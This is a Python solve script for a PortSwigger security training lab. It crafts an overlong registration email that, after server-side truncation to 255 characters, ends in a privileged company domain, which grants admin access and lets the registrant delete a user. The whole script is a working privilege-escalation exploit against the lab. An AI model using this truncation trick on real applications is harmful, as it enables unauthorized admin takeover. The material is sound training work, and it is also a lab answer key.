#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Inconsistent handling of exceptional input.

Constructs the registration email that, after truncation to 255 chars,
ends in @dontwannacry.com — granting admin access.
"""

import argparse


TARGET_DOMAIN = "@dontwannacry.com"
MAX_LENGTH = 255


def build_email(exploit_host: str) -> str:
    """Build the crafted registration email."""
    suffix = f"{TARGET_DOMAIN}.{exploit_host}"
    filler_len = MAX_LENGTH - len(TARGET_DOMAIN)
    filler = "a" * filler_len
    return filler + suffix


def main():
    parser = argparse.ArgumentParser(
        description="Generate registration email for Inconsistent Handling of Exceptional Input lab"
    )
    parser.add_argument(
        "exploit_host",
        help="Exploit server hostname (e.g. exploit-0abc.exploit-server.net)"
    )
    args = parser.parse_args()

    email = build_email(args.exploit_host)
    truncated = email[:MAX_LENGTH]

    print(f"[*] Registration email ({len(email)} chars):")
    print(f"    {email}")
    print()
    print(f"[*] Stored after truncation ({len(truncated)} chars):")
    print(f"    {truncated}")
    print()
    print("[!] Register with this email, confirm via exploit server inbox,")
    print("[!] then log in and access /admin to delete carlos.")


if __name__ == "__main__":
    main()
